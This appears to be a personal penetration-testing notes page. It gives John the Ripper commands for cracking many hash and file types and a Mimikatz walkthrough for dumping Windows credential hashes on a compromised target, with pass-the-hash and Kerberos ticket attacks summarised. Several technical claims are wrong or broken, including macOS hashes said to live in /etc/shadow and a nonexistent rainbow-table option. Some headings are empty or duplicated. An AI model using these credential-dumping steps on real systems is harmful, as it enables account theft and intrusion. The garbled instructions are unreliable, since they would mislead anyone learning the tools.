---
title: Hack Basis - Hacker Necessary Tools
tags:
  - Tools
  - Hack
  - Penetration Test
---

# Hacker Necessary Tools

### **Crack Password**

#### John The Ripper

John the Ripper is a powerful open-source password-cracking tool that is widely used by security professionals and hackers alike. 

1. **Configuring** - The configuration file is located in the `john.ini` file.

   - **Wordlist Path-** Specify the path to the wordlist file(s) you want to use for dictionary attacks.
   - **Rules Path-** Specify the path to the rules file(s) you want to use for customizing password cracking strategies.
   - **Incremental Mode-** Enable or disable incremental mode, which generates password candidates based on predefined patterns.
   - **Character Set-** Define the character set to be used for brute-force attacks.
   - **Performance Options-** Configure performance-related options to optimize the cracking speed.

2. **Basic Usage**

   ```bash
   $ john --format=md5 hashes.txt
   ```

   To crack a password using John the Ripper, you need a password hash. `hashes.txt` is a file containing one or more password hashes. John the Ripper will automatically detect the hash format based on the provided `–format` option.

3. **Advanced Techniques for Password Cracking**

   - **Wordlist based Attacks-** Utilize wordlists containing commonly used passwords, dictionaries, or custom wordlists to increase the chances of success.
   - **Brute Force Attacks-** Perform exhaustive searches by systematically trying all possible password combinations within a given character set and length range.
   - **Mask Attacks-** Define specific password patterns using masks to narrow down the search space and increase efficiency.
   - **Rule-based Attacks-** Apply custom rules to modify and manipulate password candidates generated during the cracking process.
   - **Hybrid Attacks-** Combine multiple cracking techniques to maximize the chances of cracking complex passwords.

4. **Customizing John the Ripper Rules**

   To customize the rules, you need to create a rules file in a text editor. Each rule should be written on a separate line and follow a specific syntax.

   ```
   $rule1
   ```

   To use the rules file:

   ```bash
   $ john --format=md5 --rules=myrules.txt hashes.txt
   ```

   

5. **Using Wordlists in John the Ripper**

   ```bash
   $ john --format=md5 --wordlist=mywordlist.txt hashes.txt
   ```

   

6. **Combining John the Ripper with Rainbow Tables**

   ```bash
   $ john --format=nt --tables=mytables/ntlm#1-4 hashes.txt
   ```

   Rainbow tables are precomputed tables that contain a large number of password hashes and their corresponding plaintext passwords. These tables can significantly speed up the password-cracking process by eliminating the need to compute hashes for each password candidate.

   It needs to install and configure the appropriate rainbow table files.

7. **John the Ripper on GPU: Accelerating Password Cracking**

   ```bash
   $ john --format=md5 --device=0 hashes.txt
   ```

   This step is complex, need to add more content in the future.

8. **Cracking Windows Passwords with John the Ripper**

   ```bash
   $ john --format=NT hashes.txt
   ```

   To crack Windows passwords with John the Ripper, you need to obtain the password hash file. This file can be extracted from the Windows SAM (Security Accounts Manager) database or from a backup file.

9. **Cracking Linux Passwords with John the Ripper**

   ```bash
   $ john --format=sha512crypt hashes.txt
   ```

   To crack Linux passwords, you need to extract the password hash(es) from the `/etc/shadow` file and save them in a separate file. 

10. **Cracking macOS Passwords with John the Ripper**

    ```bash
    $ john --format=sha512crypt hashes.txt
    ```

    To crack macOS passwords, you need to extract the password hash(es) from the `/etc/shadow` file or from macOS backup files. 

11. **Cracking Password Protected ZIP Files**

    - Getting the hash of the password-protected file

    ```bash
    $ zip2john encrypted_file.zip > hash.txt
    ```

    - Cracking the hash of the password-protected file

      ```bash
      $ john --format=zip hash.txt
      ```

    To crack a password-protected ZIP file, you need to use the zip2john 

12. **Cracking Password Protected PDF Files**

    - Get the hash of the PDF file

      ```bash
      cp linux.pdf /usr/share/john/
      cd /usr/share/john/
      perl pdf2john.pl linux.pdf > hash.txt
      ```

    - Crack the hask

    ```bash
    $ john --format=PDF hash.txt
    ```

13. - **Cracking Password Protected Office Documents**

    ```bash
    $ john --format=office hashes.txt
    ```

    

14. **Cracking Password Protected Office Documents**

    https://github.com/openwall/john/blob/bleeding-jumbo/run/office2john.py

    - Get the hash of the Office file

      ```bash
      ~# python office2john.py dummy.docx > hash.txt
      ```

    - Crack the hash

      ```bash
      $ john --format=office hash.txt
      ```

      

15. **Cracking Password Protected WiFi Networks**

    To crack a password-protected WiFi network, you need to capture the handshake between a client and the access point. Once you have the handshake file, you can use John the Ripper with the appropriate format option:

    ```bash
    $ john --format=wpa hash.txt
    ```

### wfuzz

### Responder

## Crack Password Hash

### Mimikatz https://github.com/gentilkiwi/mimikatz/wiki

- Capability:
  1. **Pass the hash.** Attackers use stolen password hashes to break into other systems, allowing them to move inside a network without the actual password.
  2. **Overpass the hash.** The attacker passes a unique key obtained from a domain controller, authenticates as the privileged user, and gains access to sensitive resources, such as databases, servers, and other critical systems.
  3. **Pass the ticket.** Hackers use Mimikatz to break the Kerberos protocol. It passes the Kerberos ticket to another computer, allowing them to impersonate any user account and access any resource.
  4. **Pass the key.** This type of attack is another variation of pass the hash. The attacker extracts the encryption key to break into systems instead of the password hashes and obtains sensitive credentials.
  5. **Kerberos tickets manipulation.** Mimikatz can manipulate golden and silver Kerberos tickets to gain access to systems and services protected by Kerberos authentication.

To use Mimikatz, the most important thing is the method to transfer the binary file to the target. So, please make sure you can access the target.

Assume you already have the binary file on the target:

```bash
.\mimikatz # start mimikatz
version # check system and mimikatz version
privilege::debug # grant the current account the permissions to debug processes
sekurlsa::logonPasswords full # show windwos user and password hash
# sometimes, the command above won't dump the hash password, e.g. (Null)
# We could use lsadump::sam to get hash password
lsadump::sam
```

Then you can see the hash passwords for every user.

```bash
RID  : 000003f2 (1010)
User : root
  Hash NTLM: 32ed87bdb5fdc5e9cba88547376818d4
```

